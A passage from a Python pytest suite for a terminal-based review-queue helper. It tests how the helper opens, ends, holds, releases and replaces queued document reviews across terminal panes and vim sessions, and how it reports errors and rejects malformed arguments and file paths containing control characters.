            SESSION_NAME_CALL,
            FIND_CALL,
            label_call("review: proj-x (2) from planning", tab_id="w9"),
        ],
        items=[
            first(workdir, state="submitted"),
            new_item(workdir, file=str(workdir / "b.md"), thread="wf-B: second", seq=2),
            queued_now(
                workdir, file=str(workdir / "c.md"), thread="wf-C: third", seq=3
            ),
        ],
    )


def test_edit_opens_the_next_item_after_one_ended_as_discarded(
    helper, tmp_path, workdir
):
    env = environment(tmp_path)
    store(env, first(workdir), notes=FIRST_NOTES)
    store(env, second(workdir), notes=SECOND_NOTES, item_id="i3")
    terminal = ScriptedTerminal(
        **ELSEWHERE,
        send_notes_to_asker=None,
        find_review_tab=found_tab(helper),
        label_tab=None,
    )
    vim = ScriptedVim(
        ending(helper, env, terminal, ITEM_ID, "discarded"),
        ending(helper, env, terminal, "i3", "saved"),
    )

    got = run(helper, edit_argv(env), env, terminal, vim)

    assert got == outcome(
        terminal_calls=[
            send_call(FIRST_ABORT, block="B7"),
            FIND_CALL,
            label_call("review: proj-x (1) from planning"),
            send_call("# wf-B: second\nT2", block="B8"),
            FIND_CALL,
            *END_ELSEWHERE_CALLS,
        ],
        vim_calls=[
            vim_call(env, ITEM_ID, first(workdir)),
            vim_call(env, "i3", second(workdir)),
        ],
        items=[
            first(workdir, state="aborted", abort_sent=True),
            second(workdir, state="submitted"),
        ],
    )


def test_edit_opens_the_next_item_after_one_whose_notes_could_not_be_sent(
    helper, tmp_path, workdir
):
    env = environment(tmp_path)
    store(env, first(workdir), notes=FIRST_NOTES)
    store(env, second(workdir), notes=SECOND_NOTES, item_id="i3")
    terminal = ScriptedTerminal(
        **ELSEWHERE,
        send_notes_to_asker=[helper.TerminalError("boom"), None],
        find_review_tab=found_tab(helper),
        label_tab=None,
    )
    vim = ScriptedVim(
        ending(helper, env, terminal, ITEM_ID, "saved"),
        ending(helper, env, terminal, "i3", "saved"),
    )

    got = run(helper, edit_argv(env), env, terminal, vim)

    assert got == outcome(
        terminal_calls=[
            send_call("# wf-A: first\nT1", block="B7"),
            FIND_CALL,
            label_call("review: proj-x (1) from planning"),
            send_call("# wf-B: second\nT2", block="B8"),
            FIND_CALL,
            *END_ELSEWHERE_CALLS,
        ],
        vim_calls=[
            vim_call(env, ITEM_ID, first(workdir)),
            vim_call(env, "i3", second(workdir)),
        ],
        items=[
            first(workdir, state="unsent"),
            second(workdir, state="submitted"),
        ],
        unsent={f"{STAMP}-wf-A.md": "# wf-A: first\nT1\n"},
    )


@pytest.mark.parametrize(
    "word, first_sent",
    [("saved", "# wf-A: first\nT1"), ("discarded", FIRST_ABORT)],
)
def test_edit_labels_the_tab_in_its_own_session_with_the_session_of_the_next_review(
    helper, tmp_path, workdir, word, first_sent
):
    env = environment(tmp_path)
    store(
        env,
        first(workdir, project="skills--private"),
        notes=FIRST_NOTES,
    )
    store(
        env,
        second(workdir, project="skills--private", session="S2", session_name="build"),
        notes=SECOND_NOTES,
        item_id="i3",
    )
    terminal = ScriptedTerminal(
        **ELSEWHERE,
        send_notes_to_asker=None,
        find_review_tab=found_tab(helper, session="S1"),
        label_tab=None,
    )
    vim = ScriptedVim(
        ending(helper, env, terminal, ITEM_ID, word),
        ending(helper, env, terminal, "i3", "saved"),
    )

    got = run(helper, edit_argv(env), env, terminal, vim)

    assert got.terminal_calls == [
        send_call(first_sent, block="B7"),
        ("find_review_tab", "skills--private"),
        label_call("review: skills--private (1) from build", session="S1"),
        send_call("# wf-B: second\nT2", block="B8", session="S2"),
        ("find_review_tab", "skills--private"),
        *END_ELSEWHERE_CALLS,
    ]


def test_edit_skips_the_label_when_the_review_tab_cannot_be_found(
    helper, tmp_path, workdir
):
    env = environment(tmp_path)
    store(env, first(workdir), notes=FIRST_NOTES)
    store(env, second(workdir), notes=SECOND_NOTES, item_id="i3")
    terminal = ScriptedTerminal(send_notes_to_asker=None, find_review_tab=None)
    vim = ScriptedVim(
        ending(helper, env, terminal, ITEM_ID, "saved"),
        ending(helper, env, terminal, "i3", "saved"),
    )

    got = run(helper, edit_argv(env), env, terminal, vim)

    assert got == outcome(
        terminal_calls=[
            send_call("# wf-A: first\nT1", block="B7"),
            FIND_CALL,
            send_call("# wf-B: second\nT2", block="B8"),
            FIND_CALL,
        ],
        vim_calls=[
            vim_call(env, ITEM_ID, first(workdir)),
            vim_call(env, "i3", second(workdir)),
        ],
        items=[
            first(workdir, state="submitted"),
            second(workdir, state="submitted"),
        ],
    )


def test_edit_warns_and_goes_on_when_the_tab_cannot_be_labeled(
    helper, tmp_path, workdir
):
    env = environment(tmp_path)
    store(env, first(workdir), notes=FIRST_NOTES)
    store(env, second(workdir), notes=SECOND_NOTES, item_id="i3")
    terminal = ScriptedTerminal(
        **ELSEWHERE,
        send_notes_to_asker=None,
        find_review_tab=found_tab(helper),
        label_tab=helper.TerminalError("boom"),
    )
    vim = ScriptedVim(
        ending(helper, env, terminal, ITEM_ID, "saved"),
        ending(helper, env, terminal, "i3", "saved"),
    )

    got = run(helper, edit_argv(env), env, terminal, vim)

    assert got == outcome(
        stderr="review: could not label the review tab: boom\n",
        terminal_calls=[
            send_call("# wf-A: first\nT1", block="B7"),
            FIND_CALL,
            label_call("review: proj-x (1) from planning"),
            send_call("# wf-B: second\nT2", block="B8"),
            FIND_CALL,
            *END_ELSEWHERE_CALLS,
        ],
        vim_calls=[
            vim_call(env, ITEM_ID, first(workdir)),
            vim_call(env, "i3", second(workdir)),
        ],
        items=[
            first(workdir, state="submitted"),
            second(workdir, state="submitted"),
        ],
    )


def show_argv(env, item_id=ITEM_ID):
    return ["show", str(queue_dir(env) / item_id)]


def show_call(block="B1"):
    return ("show_pane", "S1", block)


def test_show_asks_the_terminal_to_show_the_pane_that_queued_the_item_and_prints_nothing(
    helper, tmp_path
):
    env = environment(tmp_path)
    store(env, item(), notes=f"# {THREAD}\nT1: cut step 3\n")
    terminal = ScriptedTerminal(show_pane=None)

    got = run(helper, show_argv(env), env, terminal)

    assert got == outcome(terminal_calls=[show_call()], items=[item()])


def test_show_says_the_pane_is_gone_naming_the_pane_the_item_recorded(helper, tmp_path):
    env = environment(tmp_path)
    store(env, item(block="B7"))
    terminal = ScriptedTerminal(show_pane=helper.PaneGone("gone"))

    got = run(helper, show_argv(env), env, terminal)

    assert got == outcome(
        exit_code=1,
        stdout="review: pane B7 is gone\n",
        terminal_calls=[show_call("B7")],
        items=[item(block="B7")],
    )


def test_show_says_to_turn_on_remote_control_naming_the_pane_the_item_recorded(
    helper, tmp_path
):
    env = environment(tmp_path)
    store(env, item(block="B7"))
    terminal = ScriptedTerminal(show_pane=helper.RemoteControlOff("off"))

    got = run(helper, show_argv(env), env, terminal)

    assert got == outcome(
        exit_code=1,
        stdout=(
            "review: cannot show pane B7; turn on Remote Control "
            "in Rex Settings, under Rex Server\n"
        ),
        terminal_calls=[show_call("B7")],
        items=[item(block="B7")],
    )


def test_show_reports_any_other_terminal_error_on_stderr(helper, tmp_path):
    env = environment(tmp_path)
    store(env, item())
    terminal = ScriptedTerminal(show_pane=helper.TerminalError("boom"))

    got = run(helper, show_argv(env), env, terminal)

    assert got == outcome(
        exit_code=1,
        stderr="review: boom\n",
        terminal_calls=[show_call()],
        items=[item()],
    )


def test_show_of_an_item_it_cannot_read_fails_and_asks_the_terminal_nothing(
    helper, tmp_path
):
    env = environment(tmp_path)
    tab_file(env).parent.mkdir(parents=True, exist_ok=True)
    tab_file(env).write_text(TOKEN_HASH)
    terminal = ScriptedTerminal()

    got = run(helper, show_argv(env), env, terminal)

    assert (got.exit_code, got.terminal_calls) == (1, [])


class LeftTheScreen(Exception):
    pass


class ScriptedKeys:
    """The human's keys on the waiting screen: one step per poll, then they leave."""

    def __init__(self, *steps):
        self.steps = list(steps)

    def __call__(self, timeout):
        if not self.steps:
            raise LeftTheScreen()
        step = self.steps.pop(0)
        return step() if callable(step) else step


def run_watching(helper, argv, env, terminal, vim, keys):
    """run, for a tab that ends only when the human leaves: exit_code None then."""
    out, err = io.StringIO(), io.StringIO()
    try:
        code = helper.main(
            argv,
            env,
            terminal,
            HELPER,
            out,
            err,
            now=lambda: NOW,
            project=lambda: PROJECT_PATH,
            vim=vim,
            wait_key=keys,
            root=state_root_of(env),
            new_token=lambda: TOKEN,
        )
    except LeftTheScreen:
        code = None
    return observe(code, out, err, terminal, env, vim)


def screen(text):
    return f"\x1b[2J\x1b[H{text}\n"


HELD = {"state": "held", "held_for": "wf-A: first"}
HELD_LINE_2 = "\nreview: held 2 items for recheck; run review held"
WAITING_2 = screen("waiting: wf-A: first rechecking 2 items (r releases all)")
P_ENV = {"REX_BLOCK": "B7"}


def p_second(root, **overrides):
    """b.md's review, queued by pane B7 (the pane that asked for a.md)."""
    return second(root, **{"block": "B7", **overrides})


def p_third(root, **overrides):
    """c.md's review, queued by pane B7."""
    return third(root, **{"block": "B7", **overrides})


def fourth(root, **overrides):
    """d.md's review, queued by pane B8 after c.md."""
    return second(
        root,
        **{
            "thread": "wf-D: other",
            "file": str(root / "d.md"),
            "block": "B8",
            "seq": 4,
            **overrides,
        },
    )


def holding_three(root, env, **first_overrides):
    """a.md's review is open for pane B7, which also queued b.md and c.md."""
    store(env, first(root, **first_overrides), notes=FIRST_NOTES)
    store(env, p_second(root), notes=SECOND_NOTES, item_id="i2")
    store(env, p_third(root), notes=THIRD_NOTES, item_id="i3")


def waiting_with_two_held(root, env, **third_overrides):
    """a.md's review was submitted; b.md and c.md of pane B7 are held."""
    store(env, first(root, state="submitted"))
    store(env, p_second(root, **HELD), notes=SECOND_NOTES, item_id="i2")
    store(env, p_third(root, **{**HELD, **third_overrides}), item_id="i3")


def ending_saved(helper, env, terminal):
    return ending(helper, env, terminal, ITEM_ID, "saved")


def ending_discarded(helper, env, terminal):
    return ending(helper, env, terminal, ITEM_ID, "discarded")


def abandoning(helper, env, terminal):
    return quitting


@pytest.mark.parametrize(
    "making_the_step, message, first_after",
    [
        pytest.param(
            ending_saved,
            "# wf-A: first\nT1",
            {"state": "submitted"},
            id="wq_saves_and_holds",
        ),
        pytest.param(
            ending_discarded,
            FIRST_ABORT,
            {"state": "aborted", "abort_sent": True},
            id="q_bang_discards_and_holds",
        ),
        pytest.param(
            abandoning,
            FIRST_ABORT,
            {"state": "aborted", "abort_sent": True},
            id="a_vim_gone_without_a_quit_abandons_and_holds",
        ),
    ],
)
def test_ending_a_review_holds_the_asking_panes_queued_items_and_the_tab_waits(
    helper, tmp_path, workdir, making_the_step, message, first_after
):
    env = environment(tmp_path)
    holding_three(workdir, env)
    terminal = ScriptedTerminal(
        send_notes_to_asker=None, find_review_tab=found_tab(helper), label_tab=None
    )
    vim = ScriptedVim(making_the_step(helper, env, terminal))

    got = run_watching(helper, edit_argv(env), env, terminal, vim, ScriptedKeys())

    assert got == outcome(
        exit_code=None,
        stdout=WAITING_2,
        terminal_calls=[
            send_call(message + HELD_LINE_2, block="B7"),
            FIND_CALL,
            label_call("review: proj-x (2)"),
        ],
        vim_calls=[vim_call(env, ITEM_ID, first(workdir))],
        items=[
            first(workdir, **first_after),
            p_second(workdir, **HELD),
            p_third(workdir, **HELD),
        ],
    )


def test_ending_a_review_says_one_item_not_one_items(helper, tmp_path, workdir):
    env = environment(tmp_path)
    store(env, first(workdir), notes=FIRST_NOTES)
    store(env, p_second(workdir), item_id="i2")
    terminal = ScriptedTerminal(send_notes_to_asker=None)

    got = run(helper, end_argv(env, "saved"), env, terminal)

    assert got == outcome(
        terminal_calls=[
            send_call(
                "# wf-A: first\nT1\nreview: held 1 item for recheck; run review held",
                block="B7",
            )
        ],
        items=[first(workdir, state="submitted"), p_second(workdir, **HELD)],
    )


def test_a_failed_send_holds_nothing(helper, tmp_path, workdir):
    env = environment(tmp_path)
    store(env, first(workdir), notes=FIRST_NOTES)
    store(env, p_second(workdir), item_id="i2")
    terminal = ScriptedTerminal(send_notes_to_asker=helper.TerminalError("boom"))

    got = run(helper, end_argv(env, "saved"), env, terminal)

    assert got == outcome(
        exit_code=1,
        stdout=saved_message(env, f"{STAMP}-wf-A.md", block="B7"),
        terminal_calls=[
            send_call(
                "# wf-A: first\nT1\nreview: held 1 item for recheck; run review held",
                block="B7",
            )
        ],
        items=[first(workdir, state="unsent"), p_second(workdir)],
        unsent={f"{STAMP}-wf-A.md": "# wf-A: first\nT1\n"},
    )


def test_the_key_r_releases_all_held_items_and_opens_the_first_in_the_same_tab(
    helper, tmp_path, workdir
):
    env = environment(tmp_path)
    holding_three(workdir, env)
    terminal = ScriptedTerminal(
        send_notes_to_asker=None, find_review_tab=found_tab(helper), label_tab=None
    )
    vim = ScriptedVim(ending_saved(helper, env, terminal), hung_up)

    got = run_watching(helper, edit_argv(env), env, terminal, vim, ScriptedKeys("r"))

    assert got == outcome(
        stdout=WAITING_2,
        terminal_calls=[
            send_call("# wf-A: first\nT1" + HELD_LINE_2, block="B7"),
            FIND_CALL,
            label_call("review: proj-x (2)"),
            FIND_CALL,
            label_call("review: proj-x (2) from planning"),
        ],
        vim_calls=[
            vim_call(env, ITEM_ID, first(workdir)),
            vim_call(env, "i2", p_second(workdir)),
        ],
        items=[
            first(workdir, state="submitted"),
            p_second(workdir, state="open", held_for="wf-A: first"),
            p_third(workdir, state="queued", held_for="wf-A: first"),
        ],
    )


def test_any_other_key_on_the_waiting_screen_releases_nothing(
    helper, tmp_path, workdir
):
    env = environment(tmp_path)
    waiting_with_two_held(workdir, env)
    terminal = ScriptedTerminal(find_review_tab=found_tab(helper), label_tab=None)

    got = run_watching(
        helper,
        ["wait", str(queue_dir(env)), TOKEN],
        env,
        terminal,
        None,
        ScriptedKeys("x", None, "R"),
    )

    assert got == outcome(
        exit_code=None,
        stdout=WAITING_2,
        terminal_calls=[FIND_CALL, label_call("review: proj-x (2)")],
        items=[
            first(workdir, state="submitted"),
            p_second(workdir, **HELD),
            p_third(workdir, **HELD),
        ],
    )


def test_a_released_item_is_held_again_when_that_pane_next_ends_a_review(
    helper, tmp_path, workdir
):
    env = environment(tmp_path)
    holding_three(workdir, env)
    terminal = ScriptedTerminal(
        send_notes_to_asker=None, find_review_tab=found_tab(helper), label_tab=None
    )
    vim = ScriptedVim(
        ending_saved(helper, env, terminal),
        ending(helper, env, terminal, "i2", "saved"),
    )

    got = run_watching(helper, edit_argv(env), env, terminal, vim, ScriptedKeys("r"))

    assert got == outcome(
        exit_code=None,
        stdout=WAITING_2
        + screen("waiting: wf-B: second rechecking 1 item (r releases all)"),
        terminal_calls=[
            send_call("# wf-A: first\nT1" + HELD_LINE_2, block="B7"),
            FIND_CALL,
            label_call("review: proj-x (2)"),
            FIND_CALL,
            label_call("review: proj-x (2) from planning"),
            send_call(
                "# wf-B: second\nT2\nreview: held 1 item for recheck; run review held",
                block="B7",
            ),
            FIND_CALL,
            label_call("review: proj-x (1)"),
        ],
        vim_calls=[
            vim_call(env, ITEM_ID, first(workdir)),
            vim_call(env, "i2", p_second(workdir)),
        ],
        items=[
            first(workdir, state="submitted"),
            p_second(workdir, state="submitted", held_for="wf-A: first"),
            p_third(workdir, state="held", held_for="wf-B: second"),
        ],
    )


def test_an_item_from_another_pane_opens_instead_of_waiting(helper, tmp_path, workdir):
    env = environment(tmp_path)
    holding_three(workdir, env)
    store(env, fourth(workdir), item_id="i4")
    terminal = ScriptedTerminal(
        send_notes_to_asker=None, find_review_tab=found_tab(helper), label_tab=None
    )
    vim = ScriptedVim(ending_saved(helper, env, terminal), hung_up)

    got = run_watching(helper, edit_argv(env), env, terminal, vim, ScriptedKeys())

    assert got == outcome(
        terminal_calls=[
            send_call("# wf-A: first\nT1" + HELD_LINE_2, block="B7"),
            FIND_CALL,
            label_call("review: proj-x (3) from planning"),
        ],
        vim_calls=[
            vim_call(env, ITEM_ID, first(workdir)),
            vim_call(env, "i4", fourth(workdir)),
        ],
        items=[
            first(workdir, state="submitted"),
            p_second(workdir, **HELD),
            p_third(workdir, **HELD),
            fourth(workdir, state="open"),
        ],
    )


def test_the_waiting_screen_returns_after_another_panes_item_ends(
    helper, tmp_path, workdir
):
    env = environment(tmp_path)
    holding_three(workdir, env)
    store(env, fourth(workdir), notes="# wf-D: other\nT4\n", item_id="i4")
    terminal = ScriptedTerminal(
        send_notes_to_asker=None, find_review_tab=found_tab(helper), label_tab=None
    )
    vim = ScriptedVim(
        ending_saved(helper, env, terminal),
        ending(helper, env, terminal, "i4", "saved"),
    )

    got = run_watching(helper, edit_argv(env), env, terminal, vim, ScriptedKeys())

    assert got == outcome(
        exit_code=None,
        stdout=WAITING_2,
        terminal_calls=[
            send_call("# wf-A: first\nT1" + HELD_LINE_2, block="B7"),
            FIND_CALL,
            label_call("review: proj-x (3) from planning"),
            send_call("# wf-D: other\nT4", block="B8"),
            FIND_CALL,
            label_call("review: proj-x (2)"),
        ],
        vim_calls=[
            vim_call(env, ITEM_ID, first(workdir)),
            vim_call(env, "i4", fourth(workdir)),
        ],
        items=[
            first(workdir, state="submitted"),
            p_second(workdir, **HELD),
            p_third(workdir, **HELD),
            fourth(workdir, state="submitted"),
        ],
    )


@pytest.mark.parametrize("block", ["B8", "B7"])
def test_an_item_queued_while_the_waiting_screen_shows_opens_at_once_and_is_not_held(
    helper, tmp_path, workdir, block
):
    env = environment(tmp_path)
    waiting_with_two_held(workdir, env)
    terminal = ScriptedTerminal(find_review_tab=found_tab(helper), label_tab=None)
    vim = ScriptedVim(hung_up)

    def queues_d():
        store(env, fourth(workdir, block=block), item_id="i4")

    got = run_watching(
        helper,
        ["wait", str(queue_dir(env)), TOKEN],
        env,
        terminal,
        vim,
        ScriptedKeys(queues_d),
    )

    assert got == outcome(
        stdout=WAITING_2,
        terminal_calls=[
            FIND_CALL,
            label_call("review: proj-x (2)"),
            FIND_CALL,
            label_call("review: proj-x (3) from planning"),
        ],
        vim_calls=[vim_call(env, "i4", fourth(workdir, block=block))],
        items=[
            first(workdir, state="submitted"),
            p_second(workdir, **HELD),
            p_third(workdir, **HELD),
            fourth(workdir, block=block, state="open"),
        ],
    )


def test_a_released_later_item_opens_ahead_of_a_held_earlier_one(
    helper, tmp_path, workdir
):
    env = environment(tmp_path)
    waiting_with_two_held(workdir, env, state="queued")
    terminal = ScriptedTerminal(find_review_tab=found_tab(helper), label_tab=None)
    vim = ScriptedVim(hung_up)

    got = run_watching(
        helper,
        ["wait", str(queue_dir(env)), TOKEN],
        env,
        terminal,
        vim,
        ScriptedKeys(),
    )

    assert got == outcome(
        terminal_calls=[FIND_CALL, label_call("review: proj-x (2) from planning")],
        vim_calls=[vim_call(env, "i3", p_third(workdir))],
        items=[
            first(workdir, state="submitted"),
            p_second(workdir, **HELD),
            p_third(workdir, state="open", held_for="wf-A: first"),
        ],
    )


def held_argv(*args):
    return ["held", *args]


def test_held_lists_only_the_calling_panes_items_in_queue_order_with_absolute_paths(
    helper, tmp_path, workdir
):
    env = environment(tmp_path, **P_ENV)
    waiting_with_two_held(workdir, env)
    store(env, fourth(workdir, **HELD), item_id="i4")
    terminal = ScriptedTerminal(find_review_tab=found_tab(helper), pane_exists=True)

    got = run(helper, held_argv(), env, terminal)

    assert got == outcome(
        stdout=(
            f"2\twf-B: second\t{workdir / 'b.md'}\n3\twf-C: third\t{workdir / 'c.md'}\n"
        ),
        terminal_calls=[
            FIND_CALL,
            ("pane_exists", "S1", "B7"),
            ("pane_exists", "S1", "B8"),
        ],
        items=[
            first(workdir, state="submitted"),
            p_second(workdir, **HELD),
            p_third(workdir, **HELD),
            fourth(workdir, **HELD),
        ],
    )


def test_held_prints_nothing_and_exits_zero_when_nothing_is_held(
    helper, tmp_path, workdir
):
    env = environment(tmp_path, **P_ENV)
    store(env, first(workdir), notes=FIRST_NOTES)
    terminal = ScriptedTerminal(find_review_tab=found_tab(helper))

    got = run(helper, held_argv(), env, terminal)

    assert got == outcome(terminal_calls=[FIND_CALL], items=[first(workdir)])


def test_a_held_item_whose_pane_is_gone_is_queued_again_at_the_next_review_command(
    helper, tmp_path, workdir
):
    env = environment(tmp_path)
    store(env, first(workdir, state="submitted"))
    store(env, p_second(workdir, **HELD), item_id="i2")
    terminal = ScriptedTerminal(find_review_tab=found_tab(helper), pane_exists=False)

    got = run(helper, held_argv(), env, terminal)

    assert got == outcome(
        terminal_calls=[FIND_CALL, ("pane_exists", "S1", "B7")],
        items=[
            first(workdir, state="submitted"),
            p_second(workdir, state="queued", held_for="wf-A: first"),
        ],
    )


def test_a_tab_closed_by_hand_comes_back_on_the_waiting_screen_at_the_next_review_command(
    helper, tmp_path, workdir
):
    env = environment(tmp_path, **P_ENV)
    holding_three(workdir, env)
    terminal = ScriptedTerminal(
        find_review_tab=None,
        send_notes_to_asker=None,
        pane_exists=True,
        open_review_tab="w9",
        place_tab_after_asker=None,
    )

    got = run(helper, held_argv(), env, terminal)

    assert got == outcome(
        stdout=(
            f"2\twf-B: second\t{workdir / 'b.md'}\n3\twf-C: third\t{workdir / 'c.md'}\n"
        ),
        terminal_calls=[
            FIND_CALL,
            send_call(FIRST_ABORT + HELD_LINE_2, block="B7"),
            ("pane_exists", "S1", "B7"),
            (
                "open_review_tab",
                "S1",
                "review: proj-x (2)",
                [*HELPER, "wait", str(queue_dir(env)), TOKEN],
            ),
            place_call(block="B7"),
        ],
        items=[
            first(workdir, state="aborted", abort_sent=True),
            p_second(workdir, **HELD),
            p_third(workdir, **HELD),
        ],
    )


def release_argv(*args):
    return ["release", *args]


def replace_argv(*args):
    return ["replace", *args]


def test_release_queues_the_held_item_for_the_waiting_tab_and_leaves_the_others_held(
    helper, tmp_path, workdir
):
    env = environment(tmp_path, **P_ENV)
    waiting_with_two_held(workdir, env)
    terminal = ScriptedTerminal(find_review_tab=found_tab(helper), pane_exists=True)

    got = run(helper, release_argv("3"), env, terminal)

    assert got == outcome(
        stdout="review: released 3\n",
        terminal_calls=[FIND_CALL, ("pane_exists", "S1", "B7")],
        items=[
            first(workdir, state="submitted"),
            p_second(workdir, **HELD),
            p_third(workdir, state="queued", held_for="wf-A: first"),
        ],
    )


def test_release_opens_the_item_in_a_new_tab_when_no_review_tab_exists(
    helper, tmp_path, workdir
):
    env = environment(tmp_path, **P_ENV)
    waiting_with_two_held(workdir, env)
    terminal = ScriptedTerminal(
        find_review_tab=None,
        pane_exists=True,
        open_review_tab="w9",
        place_tab_after_asker=None,
    )

    got = run(helper, release_argv("2"), env, terminal)

    assert got == outcome(
        stdout="review: released 2\n",
        terminal_calls=[
            FIND_CALL,
            ("pane_exists", "S1", "B7"),
            open_call("review: proj-x (2) from planning"),
            place_call(block="B7"),
        ],
        items=[
            first(workdir, state="submitted"),
            p_second(workdir, state="open", held_for="wf-A: first"),
            p_third(workdir, **HELD),
        ],
    )


def test_replace_points_the_held_item_at_the_new_file_and_queues_it(
    helper, tmp_path, workdir
):
    env = environment(tmp_path, **P_ENV)
    waiting_with_two_held(workdir, env)
    terminal = ScriptedTerminal(find_review_tab=found_tab(helper), pane_exists=True)

    got = run(helper, replace_argv("2", "b2.md"), env, terminal)

    assert got == outcome(
        stdout="review: replaced 2\n",
        terminal_calls=[FIND_CALL, ("pane_exists", "S1", "B7")],
        items=[
            first(workdir, state="submitted"),
            p_second(
                workdir,
                state="queued",
                held_for="wf-A: first",
                file=str(workdir / "b2.md"),
            ),
            p_third(workdir, **HELD),
        ],
    )


RELEASE_USAGE = "usage: review release <id>"
REPLACE_USAGE = "usage: review replace <id> <file>"
DISPATCH_USAGE = "usage: review open|held|release|replace ..."


@pytest.mark.parametrize(
    "argv, env_overrides, stderr, code",
    [
        pytest.param(
            ["release", "9"], {}, "review: no held item 9", 2, id="release_unknown_id"
        ),
        pytest.param(
            ["release", "1"],
            {},
            "review: no held item 1",
            2,
            id="release_an_item_that_is_open",
        ),
        pytest.param(
            ["release", "4"],
            {},
            "review: item 4 was queued by another pane",
            2,
            id="release_another_panes_item",
        ),
        pytest.param(
            ["replace", "9", "b2.md"],
            {},
            "review: no held item 9",
            2,
            id="replace_unknown_id",
        ),
        pytest.param(
            ["replace", "4", "b2.md"],
            {},
            "review: item 4 was queued by another pane",
            2,
            id="replace_another_panes_item",
        ),
        pytest.param(
            ["replace", "2", "missing.md"],
            {},
            "review: no such file: missing.md",
            2,
            id="replace_with_a_file_that_does_not_exist",
        ),
        pytest.param(
            ["replace", "9", "missing.md"],
            {},
            "review: no held item 9",
            2,
            id="an_id_not_held_is_refused_before_the_file_is_looked_at",
        ),
        pytest.param(
            ["replace", "4", "missing.md"],
            {},
            "review: item 4 was queued by another pane",
            2,
            id="another_panes_item_is_refused_before_the_file_is_looked_at",
        ),
        pytest.param(["release"], {}, RELEASE_USAGE, 2, id="release_without_an_id"),
        pytest.param(["release", "x"], {}, RELEASE_USAGE, 2, id="release_a_word"),
        pytest.param(["release", "2", "3"], {}, RELEASE_USAGE, 2, id="release_two_ids"),
        pytest.param(["replace"], {}, REPLACE_USAGE, 2, id="replace_without_arguments"),
        pytest.param(
            ["replace", "2"], {}, REPLACE_USAGE, 2, id="replace_without_a_file"
        ),
        pytest.param(
            ["replace", "x", "b2.md"], {}, REPLACE_USAGE, 2, id="replace_a_word_id"
        ),
        pytest.param([], {}, DISPATCH_USAGE, 2, id="no_subcommand"),
        pytest.param(["frobnicate"], {}, DISPATCH_USAGE, 2, id="an_unknown_subcommand"),
    ],
)
def test_release_and_replace_refuse_before_any_terminal_action_or_write(
    helper, tmp_path, workdir, argv, env_overrides, stderr, code
):
    env = environment(tmp_path, **{**P_ENV, **env_overrides})
    store(env, first(workdir), notes=FIRST_NOTES)
    store(env, p_second(workdir, **HELD), item_id="i2")
    store(env, fourth(workdir, **HELD), item_id="i4")
    terminal = ScriptedTerminal()

    got = run(helper, argv, env, terminal)

    assert got == outcome(
        exit_code=code,
        stderr=stderr + "\n",
        items=[
            first(workdir),
            p_second(workdir, **HELD),
            fourth(workdir, **HELD),
        ],
    )


@pytest.mark.parametrize("name", CONTROL_NAMES)
def test_replace_refuses_an_existing_file_whose_path_has_a_control_character(
    helper, tmp_path, workdir, name
):
    (workdir / name).write_text("hostile\n")
    env = environment(tmp_path, **P_ENV)
    store(env, first(workdir))
    store(env, p_second(workdir, **HELD), item_id="i2")
    terminal = ScriptedTerminal()

    got = run(helper, replace_argv("2", name), env, terminal)

    assert got == outcome(
        exit_code=2,
        stderr=REPLACE_USAGE + "\n",
        items=[first(workdir), p_second(workdir, **HELD)],
    )


def a_pane_whose_item_is_held_but_is_gone(root, env):
    """Pane B7 holds b.md (item 2); pane B8 holds c.md (item 3) and is gone."""
    store(env, first(root, state="submitted"))
    store(env, p_second(root, **HELD), item_id="i2")
    store(env, p_third(root, block="B8", **HELD), item_id="i3")


GONE_PANE_CALLS = [FIND_CALL, ("pane_exists", "S1", "B7"), ("pane_exists", "S1", "B8")]


def test_release_notices_a_gone_pane_and_queues_its_held_items_again(
    helper, tmp_path, workdir
):
    env = environment(tmp_path, **P_ENV)
    a_pane_whose_item_is_held_but_is_gone(workdir, env)
    terminal = ScriptedTerminal(
        find_review_tab=found_tab(helper), pane_exists=[True, False]
    )

    got = run(helper, release_argv("2"), env, terminal)

    assert got == outcome(
        stdout="review: released 2\n",
        terminal_calls=GONE_PANE_CALLS,
        items=[
            first(workdir, state="submitted"),
            p_second(workdir, state="queued", held_for="wf-A: first"),
            p_third(workdir, block="B8", state="queued", held_for="wf-A: first"),
        ],
    )


def test_replace_notices_a_gone_pane_and_queues_its_held_items_again(
    helper, tmp_path, workdir
):
    env = environment(tmp_path, **P_ENV)
    a_pane_whose_item_is_held_but_is_gone(workdir, env)
    terminal = ScriptedTerminal(
        find_review_tab=found_tab(helper), pane_exists=[True, False]
    )

    got = run(helper, replace_argv("2", "b2.md"), env, terminal)

    assert got == outcome(
        stdout="review: replaced 2\n",
        terminal_calls=GONE_PANE_CALLS,
        items=[
            first(workdir, state="submitted"),
            p_second(
                workdir,
                state="queued",
                held_for="wf-A: first",
                file=str(workdir / "b2.md"),
            ),
            p_third(workdir, block="B8", state="queued", held_for="wf-A: first"),
        ],
    )


def test_an_open_from_another_pane_while_the_tab_waits_queues_unheld_and_relabels(
    helper, tmp_path, workdir
):
    env = environment(tmp_path, REX_BLOCK="B8")
    waiting_with_two_held(workdir, env)
    terminal = ScriptedTerminal(
        session_name="planning",
        find_review_tab=found_tab(helper),
        pane_exists=True,
        label_tab=None,
    )

    got = run(helper, open_argv(file="d.md", thread="wf-D: other"), env, terminal)

    assert got == outcome(
        stdout="review: queued wf-D: other (3 in queue)\n",
        terminal_calls=[
            SESSION_NAME_CALL,
            FIND_CALL,
            ("pane_exists", "S1", "B7"),
            label_call("review: proj-x (3)"),
        ],
        items=[
            first(workdir, state="submitted"),
            p_second(workdir, **HELD),
            p_third(workdir, **HELD),
            fourth(workdir),
        ],
    )


def test_open_queues_the_held_items_of_a_gone_pane_again(helper, tmp_path, workdir):
    env = environment(tmp_path, REX_BLOCK="B8")
    store(env, first(workdir, state="submitted"))
    store(env, p_second(workdir, **HELD), item_id="i2")
    terminal = ScriptedTerminal(
        session_name="planning",
        find_review_tab=found_tab(helper),
        pane_exists=False,
        label_tab=None,
    )

    got = run(helper, open_argv(file="d.md", thread="wf-D: other"), env, terminal)

    assert got == outcome(
        stdout="review: queued wf-D: other (2 in queue)\n",
        terminal_calls=[
            SESSION_NAME_CALL,
            FIND_CALL,
            ("pane_exists", "S1", "B7"),
            label_call("review: proj-x (2)"),
        ],
        items=[
            first(workdir, state="submitted"),
            p_second(workdir, state="queued", held_for="wf-A: first"),
            fourth(workdir, seq=3),
        ],
    )


@pytest.mark.parametrize(
    "argv, env_overrides, project, stderr, code",
    [
        pytest.param(
            ["held", "x"],
            {},
            PROJECT_PATH,
            DISPATCH_USAGE,
            2,
            id="an_extra_argument",
        ),
        pytest.param(
            ["held"],
            {},
            None,
